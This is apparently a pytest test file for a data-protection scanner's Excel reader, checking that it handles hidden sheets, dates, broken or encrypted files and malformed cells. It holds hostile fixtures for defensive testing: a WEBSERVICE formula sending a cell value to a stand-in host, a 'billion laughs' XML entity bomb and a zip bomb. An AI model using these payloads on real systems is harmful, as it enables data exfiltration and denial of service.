"""Excel files as a source: sheets, hidden parts, merged cells, dates, passwords and files made to do harm. Made-up data
only; scan() fails when a value comes out of a scan."""

import datetime
import re
import zipfile

import pytest
from files_helpers import (
    MAIN,
    RELS,
    Made,
    held,
    kinds,
    notes,
    outcome,
    put,
    raw_xlsx,
    read,
    scan,
    tables,
    why,
    xlsx,
    zipped,
)

from dpdp_guard.scanners import files, xlsx_reader

NAMES = ["Name", "Mobile_No", "Aadhaar_No", "City", "Joined_On"]


def people(made, n=40):
    """The list of files_helpers.Made.people with real numbers and real dates in the cells, as Excel keeps them."""
    head, *rows = made.people(n)
    return [
        head,
        *([name, int(m), int(a), city, datetime.datetime.fromisoformat(day)] for name, m, a, city, day in rows),
    ]


# ---------------------------------------------------------------- sheets
def test_every_sheet_is_a_table_also_a_hidden_one(tmp_path):
    made = Made()

    def hide(wb):
        wb["Old staff"].sheet_state = "hidden"
        wb["Lookup"].sheet_state = "veryHidden"

    staff = {"Customers": people(made), "Old staff": people(made), "Lookup": [["Code", "Place"], ["A1", "Pune"]] * 9}
    put(tmp_path, "crm.xlsx", xlsx(staff, hide))
    out = scan(tmp_path, made)
    assert tables(out) == {"Customers": NAMES, "Old_staff": NAMES, "Lookup": ["Code", "Place"]}
    assert kinds(out, "Old_staff", "Aadhaar_No") == {"AADHAAR"} and kinds(out, "Old_staff", "Mobile_No") == {"PHONE"}
    assert (read(out, "Old_staff")["hidden"], read(out, "Customers")["hidden"]) == (True, False)
    assert read(out, "Old_staff")["sheet"] == "Old staff" and "hidden sheet" in notes(out, "Old_staff")
    assert "hidden sheet" in notes(out, "Lookup") and not out["errors"]


def test_a_sheet_without_a_name_of_its_own_takes_that_of_the_file(tmp_path):
    made = Made()
    put(tmp_path, "customers 2026.xlsx", xlsx({"Sheet1": people(made)}))
    put(
        tmp_path, "vendors.xlsx", xlsx({"Sheet1": [["Code", "Rate"], ["a", 1]], "Sheet2": [["Code", "Rate"], ["b", 2]]})
    )
    out = scan(tmp_path, made)
    assert set(tables(out)) == {"customers_2026", "vendors", "vendors_2"}


def test_an_empty_sheet_and_a_sheet_with_a_chart_only(tmp_path):
    made = Made()
    put(tmp_path, "a.xlsx", xlsx({"Customers": people(made), "Sheet2": []}))
    out = scan(tmp_path, made)
    assert list(tables(out)) == ["Customers"] and not out["errors"]


# ---------------------------------------------------------------- the row of names
def test_merged_names_and_a_title(tmp_path):
    made = Made()
    rows = [
        ["Green Valley School - admissions"],
        [],
        ["Student", None, None, "Father", None],
        ["Name", "Class", "Date of Birth", "Name", "Mobile No."],
        *([made.name(), "5", datetime.date(2015, 1 + i % 12, 3), made.name(), int(made.phone())] for i in range(30)),
    ]

    def merge(wb):
        ws = wb["Sheet1"]
        for where in ("A1:E1", "A3:C3", "D3:E3", "B6:B8"):
            ws.merge_cells(where)

    put(tmp_path, "admissions.xlsx", xlsx({"Sheet1": rows}, merge))
    out = scan(tmp_path, made)
    assert tables(out) == {
        "admissions": [
            "Student > Name",
            "Student > Class",
            "Student > Date_of_Birth",
            "Father > Name",
            "Father > Mobile_No",
        ]
    }
    assert read(out, "admissions")["rows"] == 30 and read(out, "admissions")["header_row"] == 4
    assert "merged" in notes(out, "admissions") and held(out, "admissions", "Student > Date_of_Birth")["minors"] == 30


def test_a_list_without_names(tmp_path):
    made = Made()
    put(tmp_path, "list.xlsx", xlsx({"Sheet1": people(made)[1:]}))
    out = scan(tmp_path, made)
    assert tables(out) == {"list": [f"column_{i}" for i in range(1, 6)]} and read(out, "list")["rows"] == 40


def test_a_table_that_does_not_start_in_the_corner(tmp_path):
    made = Made()
    rows = [[], [], *([None, None, *r] for r in people(made))]
    put(tmp_path, "customers.xlsx", xlsx({"Data": rows}))
    out = scan(tmp_path, made)
    assert tables(out) == {"Data": NAMES} and read(out, "Data")["header_row"] == 3
    assert read(out, "Data")["letters"]["Name"] == "C"


def test_hidden_columns_and_rows_are_read_and_said(tmp_path):
    made = Made()

    def hide(wb):
        ws = wb["Customers"]
        ws.column_dimensions["C"].hidden = True
        ws.row_dimensions[5].hidden = ws.row_dimensions[6].hidden = True

    put(tmp_path, "c.xlsx", xlsx({"Customers": people(made)}, hide))
    out = scan(tmp_path, made)
    assert held(out, "Customers", "Aadhaar_No")["values"]["AADHAAR"]["count"] == 40
    assert "1 hidden column (Aadhaar_No)" in notes(out, "Customers") and "2 hidden rows" in notes(out, "Customers")


# ---------------------------------------------------------------- cells
def cells(rows: list[str]) -> str:
    return "<sheetData>" + "".join(f"<row>{r}</row>" for r in rows) + "</sheetData>"


def test_every_way_to_write_a_cell(tmp_path):
    """Written by other programs: no cell addresses, texts in the cell, texts in parts, reading aids in Japanese."""
    made = Made()
    shared = "<sst><si><t>Mobile</t></si><si><r><t>Aad</t></r><r><t>haar</t></r><rPh sb='0' eb='1'><t>xx</t></rPh></si></sst>"
    rows = [
        '<c t="s"><v>0</v></c><c t="s"><v>1</v></c><c t="inlineStr"><is><t>Name</t></is></c><c t="str"><v>Paid</v></c>'
    ]
    for _ in range(30):
        phone, aadhaar = made.phone(), made.aadhaar()
        e = f"{aadhaar[0]}.{aadhaar[1:]}E+11"
        rows.append(
            f'<c><v>{phone}.0</v></c><c><v>{e}</v></c><c t="inlineStr"><is><r><t>{made.name()}</t></r></is></c>'
            '<c t="b"><v>1</v></c>'
        )
    put(tmp_path, "c.xlsx", raw_xlsx({"People": cells(rows)}, {"xl/sharedStrings.xml": shared}))
    out = scan(tmp_path, made)
    assert tables(out) == {"People": ["Mobile", "Aadhaar", "Name", "Paid"]}
    assert held(out, "People", "Mobile")["values"]["PHONE"]["count"] == 30
    assert held(out, "People", "Aadhaar")["values"]["AADHAAR"]["count"] == 30


def test_the_names_of_the_parts_may_have_a_prefix(tmp_path):
    made = Made()
    body = cells([f'<c t="str"><v>{h}</v></c>' for h in ["Mobile", *(made.phone() for _ in range(30))]])
    book = raw_xlsx({"Calls": ""})
    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    sheet = re.sub(r"<(/?)(\w)", r"<\1x:\2", body)
    book = _change(book, {"xl/worksheets/sheet1.xml": f'<x:worksheet xmlns:x="{ns}">{sheet}</x:worksheet>'})
    put(tmp_path, "calls.xlsx", book)
    assert kinds(scan(tmp_path, made), "Calls", "Mobile") == {"PHONE"}


def test_the_size_that_a_file_states_is_not_believed(tmp_path):
    made = Made()
    book = xlsx({"Customers": people(made)})
    with zipfile.ZipFile(_io(book)) as z:
        sheet = z.read("xl/worksheets/sheet1.xml").decode()
    book = _change(book, {"xl/worksheets/sheet1.xml": re.sub(r'<dimension ref="[^"]*"', '<dimension ref="A1"', sheet)})
    put(tmp_path, "c.xlsx", book)
    assert read(scan(tmp_path, made), "Customers")["rows"] == 40


def test_formulas_are_never_calculated(tmp_path):
    """A result that the file holds is read; a formula without one is counted. What a formula says is never shown."""
    made = Made()
    rows = ['<c t="str"><v>Mobile</v></c><c t="str"><v>Total</v></c>']
    for i in range(30):
        rows.append(f'<c><f>A{i}</f><v>{made.phone()}</v></c><c><f>WEBSERVICE("http://x.example/"&amp;A2)</f></c>')
    put(tmp_path, "c.xlsx", raw_xlsx({"Calls": cells(rows)}))
    out = scan(tmp_path, made)
    assert kinds(out, "Calls", "Mobile") == {"PHONE"} and "WEBSERVICE" not in str(out)
    assert "30 formulas have no saved result" in notes(out, "Calls")
    assert outcome(out, "DB-INV-003") != "Passed" and outcome(out, "DB-SEC-001") != "Passed"


@pytest.mark.parametrize("old", [False, True])
def test_dates_are_read_as_dates(tmp_path, old):
    made = Made()
    formats = "d-mmm-yy", "[$-409]dd/mm/yyyy;@", 'yyyy"-"mm'
    styles = (
        "<styleSheet><numFmts>"
        + "".join(
            f'<numFmt numFmtId="{170 + i}" formatCode="{f.replace(chr(34), "&quot;")}"/>' for i, f in enumerate(formats)
        )
        + '</numFmts><cellXfs><xf numFmtId="0"/><xf numFmtId="14"/><xf numFmtId="170"/><xf numFmtId="171"/></cellXfs></styleSheet>'
    )
    start = 40000 - (1462 if old else 0)  # 6 July 2009, counted from 1900 or from 1904
    rows = ["".join(f'<c t="str"><v>{h}</v></c>' for h in ("Name", "Birth Date", "DOB of child", "Joined On", "Marks"))]
    for i in range(30):
        rows.append(
            f'<c t="str"><v>{made.name()}</v></c><c s="1"><v>{start + i}</v></c><c s="2"><v>{start + i}</v></c>'
            f'<c s="3"><v>{start + 6000}</v></c><c s="0"><v>{start}</v></c>'
        )
    book = '<workbookPr date1904="1"/>' if old else ""
    put(tmp_path, "c.xlsx", raw_xlsx({"Pupils": cells(rows)}, {"xl/styles.xml": styles}, book))
    out = scan(tmp_path, made)
    assert held(out, "Pupils", "Birth_Date")["minors"] == 30 and held(out, "Pupils", "DOB_of_child")["minors"] == 30
    assert outcome(out, "DB-RET-001") != "Needs Review"
    marks = next(c for c in out["inventory"]["columns"] if c["column"] == "Marks")
    assert marks["data_type"] == "whole number"


def test_zeros_that_only_the_format_shows(tmp_path):
    made = Made()

    def zeros(wb):
        for row in wb["Accounts"].iter_rows(min_row=2, min_col=2, max_col=2):
            row[0].number_format = "00000000000000"

    accounts = [["Name", "Account Number", "IFSC"]]
    for _ in range(30):
        n = "00" + made.digits(12)
        made.keep(n)
        accounts.append([made.name(), int(n), "SBIN0001234"])
    put(tmp_path, "a.xlsx", xlsx({"Accounts": accounts}, zeros))
    out = scan(tmp_path, made)
    assert held(out, "Accounts", "Account_Number")["profile"]["length"] == [14, 14]


def test_a_card_number_as_a_number_lost_its_last_digit(tmp_path):
    """Excel keeps 15 digits: 4111111111111111 becomes 4111111111111110. Said, and never a pass."""
    made = Made()
    rows = [["Name", "Card Number", "Joined On"]]
    rows += [[made.name(), int(made.card()[:15] + "0"), datetime.date(2026, 1, 5)] for _ in range(30)]
    put(tmp_path, "cards.xlsx", xlsx({"Cards": rows}))
    out = scan(tmp_path, made)
    assert "Excel keeps only 15 digits" in notes(out, "Cards")
    assert outcome(out, "DB-SEC-001") != "Passed"


def test_a_very_wide_sheet(tmp_path):
    made = Made()
    head = ["Name", *(f"Q{i}" for i in range(2, 1200)), "Mobile No."]
    rows = [[made.name(), *([4] * 1198), int(made.phone())] for _ in range(25)]
    put(tmp_path, "survey.xlsx", xlsx({"Answers": [head, *rows]}))
    out = scan(tmp_path, made)
    assert "PHONE" in kinds(out, "Answers", "columns_1101_to_1200") and "1,200 columns" in notes(out, "Answers")


# ---------------------------------------------------------------- what else a workbook can hold
def test_what_is_in_a_workbook_beside_its_cells_is_said(tmp_path):
    made = Made()
    extra = {
        "xl/comments1.xml": f"<comments><commentList><comment ref='A2'><text><t>call {made.phone()}</t></text></comment></commentList></comments>",
        "xl/media/image1.png": b"\x89PNG....",
        "xl/embeddings/oleObject1.bin": b"....",
        "xl/pivotCache/pivotCacheRecords1.xml": f"<pivotCacheRecords><r><s v='{made.name()}'/></r></pivotCacheRecords>",
        "xl/externalLinks/externalLink1.xml": "<externalLink/>",
        "xl/drawings/drawing1.xml": "<wsDr/>",
        "xl/vbaProject.bin": b"....",
    }
    rows = ['<c t="str"><v>Item</v></c><c t="str"><v>Price</v></c>', *(["<c><v>1</v></c><c><v>2</v></c>"] * 25)]
    put(tmp_path, "stock.xlsm", raw_xlsx({"Stock": cells(rows)}, extra))
    out = scan(tmp_path, made)
    said = notes(out, "Stock")
    for part in ("1 comment", "1 picture", "1 attached file", "pivot table", "other workbook", "Macros were not run"):
        assert part in said, part
    assert outcome(out, "DB-SEC-001") == "Not Tested" and "stock.xlsm" in why(out, "DB-SEC-001")


# ---------------------------------------------------------------- files that cannot be opened
def _not_opened(tmp_path, name, content, reason):
    made = Made()
    put(tmp_path, name, content)
    put(tmp_path, "items.csv", "Item,Price,Added On\r\n" + "pen,4,2026-01-02\r\n" * 30)
    out = scan(tmp_path, made)
    told = out["inventory"]["files"]["not_opened"]
    assert [x["file"] for x in told] == [name] and reason in told[0]["why"], told
    assert any(name in e for e in out["errors"]) and not out["stats"]["complete"]
    for rule in ("DB-SEC-001", "DB-INV-003", "DB-SEC-002"):
        assert outcome(out, rule) not in ("Passed", "Not Applicable")
    assert name in why(out, "DB-SEC-001")
    return out


def test_a_file_with_a_password(tmp_path):
    """Excel puts the encrypted workbook into an older kind of container."""
    ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 1016 + "EncryptedPackage".encode("utf-16-le") + b"\0" * 5000
    _not_opened(tmp_path, "salaries.xlsx", ole, "protected with a password")


def test_a_zip_with_a_password(tmp_path):
    book = bytearray(xlsx({"Customers": people(Made())}))
    for mark, at in ((b"PK\x01\x02", 8), (b"PK\x03\x04", 6)):
        i = book.find(mark)
        while i >= 0:
            book[i + at] |= 1
            i = book.find(mark, i + 4)
    _not_opened(tmp_path, "salaries.xlsx", bytes(book), "protected with a password")


@pytest.mark.parametrize("cut", [200, 2000])
def test_a_broken_file(tmp_path, cut):
    _not_opened(tmp_path, "crm.xlsx", xlsx({"Customers": people(Made())})[:-cut], "broken")


def test_a_file_that_breaks_off_in_the_middle_of_a_sheet(tmp_path):
    made = Made()
    rows = [f'<c t="str"><v>{h}</v></c>' for h in ["Mobile", *(made.phone() for _ in range(3000))]]
    sheet = "<sheetData>" + "".join(f"<row>{r}</row>" for r in rows) + "<row><c"
    put(tmp_path, "calls.xlsx", raw_xlsx({"Calls": sheet}))
    out = scan(tmp_path, made)
    assert kinds(out, "Calls", "Mobile") == {"PHONE"}, "what can be read is read"
    assert any("Calls" in e and "broken" in e for e in out["errors"])


def one(at: str | None, value: str, more: str = "") -> str:
    address = "" if at is None else f'r="{at}" '
    return f'<c {address}{more}t="str"><v>{value}</v></c>'


def with_an_odd_row(made, odd: str, first: bool) -> bytes:
    """Thirty people, and one odd row before or after them."""
    people = "".join(
        f'<row r="{i}">{one(f"A{i}", made.name())}{one(f"B{i}", made.phone())}</row>' for i in range(2, 32)
    )
    names = f'<row r="1">{one("A1", "Name")}{one("B1", "Mobile")}</row>'
    return raw_xlsx({"Calls": f"<sheetData>{names}{odd + people if first else people + odd}</sheetData>"})


@pytest.mark.parametrize("first", [True, False])
@pytest.mark.parametrize(
    "at",
    ["1", "$", "$B$40", "b40", "\u0915\u0966", "XFE40", "A" * 300_000],
    ids=["digits", "sign", "signs", "small", "hindi", "beyond", "long"],
)
def test_a_cell_with_an_address_that_does_not_exist_is_skipped_and_said(tmp_path, at, first):
    """It lost the whole sheet, or took the place of the cell before it, and the check passed."""
    made = Made()
    odd = f'<row r="40">{one("A40", made.name())}{one("B40", made.phone())}{one(at, "lost")}{one("D40", made.email())}</row>'
    put(tmp_path, "c.xlsx", with_an_odd_row(made, odd, first))
    out = scan(tmp_path, made)
    assert read(out, "Calls")["rows"] == 31 and not out["errors"]
    assert held(out, "Calls", "Mobile")["values"]["PHONE"]["count"] == 31, "no other cell is lost"
    assert "EMAIL" in str(out["inventory"]["tables"]), "the cells after it are read at their own place"
    assert "1 cell has an address that does not exist: skipped" in notes(out, "Calls")
    assert outcome(out, "DB-SEC-001") == "Not Tested" and "1 cell has an address" in why(out, "DB-SEC-001")


@pytest.mark.parametrize("first", [True, False])
@pytest.mark.parametrize("number", [10**30, -(10**30), 2**63])
def test_a_row_with_a_number_that_does_not_exist_is_skipped_and_said(tmp_path, number, first):
    made = Made()
    odd = f'<row r="{number}">{one(None, made.name())}{one(None, made.phone())}</row><row>{one(None, "x")}{one(None, made.phone())}</row>'
    put(tmp_path, "c.xlsx", with_an_odd_row(made, odd, first))
    out = scan(tmp_path, made)
    assert read(out, "Calls")["rows"] == 31 and not out["errors"], "only this row is skipped, not the one after it"
    assert held(out, "Calls", "Mobile")["values"]["PHONE"]["count"] == 31
    assert "1 row has a number that does not exist: skipped" in notes(out, "Calls")
    assert outcome(out, "DB-SEC-001") == "Not Tested" and "1 row has a number" in why(out, "DB-SEC-001")


def test_two_cells_with_one_address_lose_nothing_in_silence(tmp_path):
    """The second one replaced the first, and thirty Aadhaar numbers were gone while the check passed."""
    made = Made()
    names = f'<row r="1">{one("A1", "Name")}{one("B1", "Remark")}</row>'
    rows = "".join(
        f'<row r="{i}">{one(f"A{i}", made.name())}{one(f"B{i}", made.aadhaar())}{one(f"B{i}", "ok")}{one(f"A{i}", "")}</row>'
        for i in range(2, 32)
    )
    put(tmp_path, "c.xlsx", raw_xlsx({"Calls": f"<sheetData>{names}{rows}</sheetData>"}))
    out = scan(tmp_path, made)
    assert held(out, "Calls", "Remark")["values"]["AADHAAR"]["count"] == 30, "the first one stays"
    assert "30 cells have the address of another cell: skipped" in notes(out, "Calls")
    assert outcome(out, "DB-SEC-001") == "Failed" and outcome(out, "DB-SEC-002") != "Passed"


def test_a_cell_out_of_order_is_read_at_its_place(tmp_path):
    made = Made()
    row = f'<row r="40">{one("C40", made.email())}{one("A40", made.name())}{one("B40", made.phone())}</row>'
    put(tmp_path, "c.xlsx", with_an_odd_row(made, row, False))
    out = scan(tmp_path, made)
    assert held(out, "Calls", "Mobile")["values"]["PHONE"]["count"] == 31 and "skipped" not in notes(out, "Calls")


def test_without_an_odd_cell_the_same_sheet_passes(tmp_path):
    """So the two tests above show that the skipped cell is what keeps the check open."""
    made = Made()
    odd = (
        f'<row r="40">{one("A40", made.name())}{one("1", "")}</row><row r="{10**30}"></row>'  # nothing in them: no loss
    )
    put(tmp_path, "c.xlsx", with_an_odd_row(made, odd, False))
    out = scan(tmp_path, made)
    assert outcome(out, "DB-SEC-001") == "Passed" and "skipped" not in notes(out, "Calls")


@pytest.mark.parametrize("row", [f'<row r="1">{one("1", "x")}</row>', f'<row r="{10**30}">{one("A1", "x")}</row>'])
def test_a_sheet_with_nothing_but_skipped_cells_is_not_empty(tmp_path, row):
    _not_opened(tmp_path, "c.xlsx", raw_xlsx({"Calls": f"<sheetData>{row}</sheetData>"}), "not a usual Excel file")


@pytest.mark.parametrize(
    "cell", ['<c r="C40" s="-9"><v>12345678</v></c>', '<c r="C40" s="1"><v>2958465</v></c>'], ids=["style", "last day"]
)
def test_an_odd_format_costs_no_sheet(tmp_path, cell):
    """A style that does not exist, and a day after the year 9999 in a workbook that counts from 1904."""
    made = Made()
    put(tmp_path, "c.xlsx", _change(with_an_odd_row(made, f'<row r="40">{one("A40", "x")}{cell}</row>', True), {
        "xl/workbook.xml": f'<workbook {MAIN} xmlns:r="{RELS}"><workbookPr date1904="1"/><sheets><sheet name="Calls" sheetId="1" r:id="rId1"/></sheets></workbook>',
        "xl/styles.xml": '<styleSheet><cellXfs><xf numFmtId="0"/><xf numFmtId="14"/></cellXfs></styleSheet>',
    }))  # fmt: skip
    out = scan(tmp_path, made)
    assert read(out, "Calls")["rows"] == 31 and not out["errors"]
    assert held(out, "Calls", "Mobile")["values"]["PHONE"]["count"] == 30


def test_a_zip_bomb_is_refused(tmp_path, monkeypatch):
    monkeypatch.setattr(xlsx_reader, "UNPACKED", 3_000_000)
    rows = "<sheetData>" + "<row><c><v>1</v></c></row>" * 300_000 + "</sheetData>"
    book = raw_xlsx({"Bomb": rows})
    assert len(book) < 100_000
    put(tmp_path, "bomb.xlsx", book)
    out = scan(tmp_path)
    assert any("too large when unpacked" in e for e in out["errors"]) and outcome(out, "DB-SEC-001") != "Passed"


def test_one_endless_text_does_not_fill_the_memory(tmp_path):
    import tracemalloc

    book = raw_xlsx({"Long": f'<sheetData><row><c t="str"><v>{"9" * 60_000_000}</v></c></row></sheetData>'})
    put(tmp_path, "long.xlsx", book)
    tracemalloc.start()
    scan(tmp_path)
    assert tracemalloc.get_traced_memory()[1] < 40_000_000
    tracemalloc.stop()


@pytest.mark.parametrize("part", ["xl/worksheets/sheet1.xml", "xl/sharedStrings.xml", "xl/workbook.xml"])
def test_entities_are_refused(tmp_path, part):
    """The "billion laughs": a few lines that would unpack to gigabytes."""
    laughs = "".join(f'<!ENTITY l{i} "{f"&l{i - 1};" * 10}">' for i in range(1, 10))
    bomb = f'<!DOCTYPE x [<!ENTITY l0 "lol">{laughs}]><x>&l9;</x>'
    book = raw_xlsx(
        {"Calls": cells(['<c t="s"><v>0</v></c>'])}, {"xl/sharedStrings.xml": "<sst><si><t>a</t></si></sst>"}
    )
    _not_opened(tmp_path, "calls.xlsx", _change(book, {part: bomb}), "not a usual Excel file")


@pytest.mark.parametrize(
    "name, content, kind",
    [
        (
            "old.xls",
            b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 2000 + "Workbook".encode("utf-16-le"),
            "Excel files of the old kind (.xls)",
        ),
        (
            "data.xlsb",
            zipped({"xl/workbook.bin": b"..", "[Content_Types].xml": ""}),
            "Excel files of the binary kind (.xlsb)",
        ),
        ("data.ods", zipped({"mimetype": "application/vnd.oasis.opendocument.spreadsheet"}), "OpenDocument files"),
    ],
)
def test_kinds_that_are_not_read_yet(tmp_path, name, content, kind):
    put(tmp_path, name, content)
    put(tmp_path, "items.csv", "Item,Price,Added On\r\n" + "pen,4,2026-01-02\r\n" * 30)
    out = scan(tmp_path)
    assert out["inventory"]["files"]["not_read"] == [{"kind": kind, "number": 1}]
    assert outcome(out, "DB-SEC-001") == "Not Tested" and kind in why(out, "DB-SEC-001")


def test_the_content_decides_not_the_ending(tmp_path):
    """Many programs write a plain table and call it .xls."""
    made = Made()
    head, *rows = made.people(30)
    put(tmp_path, "export.xls", "\r\n".join("\t".join(r) for r in [head, *rows]))
    put(tmp_path, "book.csv", xlsx({"Staff": people(made)}))
    out = scan(tmp_path, made)
    assert tables(out) == {"export": NAMES, "Staff": NAMES}


def test_quick_reads_the_names_only(tmp_path):
    made = Made()
    put(tmp_path, "crm.xlsx", xlsx({"Customers": people(made)}))
    out = scan(tmp_path, made, max_values=0)
    assert tables(out) == {"Customers": NAMES} and out["stats"]["values_sampled"] == 0


def test_a_large_sheet_is_read_up_to_the_limit(tmp_path, monkeypatch):
    monkeypatch.setattr(files, "ROWS", 100)
    rows = [["Item", "Price", "Added On"], *([f"i{i}", i, "2026-01-02"] for i in range(400))]
    put(tmp_path, "stock.xlsx", xlsx({"Stock": rows}))
    out = scan(tmp_path)
    assert read(out, "Stock")["rows"] == 100 and any("first 100 of" in e for e in out["errors"])


# ---------------------------------------------------------------- the same as another reader
def test_the_same_cells_as_openpyxl(tmp_path):
    from openpyxl import load_workbook

    made = Made(3)
    path = put(tmp_path, "crm.xlsx", xlsx({"Customers": people(made, 60)}))
    with path.open("rb") as f:
        book = xlsx_reader.Book(f)
        ours = [cells for _, cells in book.rows(book.sheets[0])]
    theirs = [
        [x.isoformat(" ")[:10] if isinstance(x, datetime.datetime) else str(x) for x in row]
        for row in load_workbook(path, data_only=True)["Customers"].iter_rows(values_only=True)
    ]
    assert ours == theirs


def _io(raw):
    import io

    return io.BytesIO(raw)


def _change(book: bytes, parts: dict) -> bytes:
    with zipfile.ZipFile(_io(book)) as z:
        return zipped({n: z.read(n) for n in z.namelist() if n not in parts} | parts)
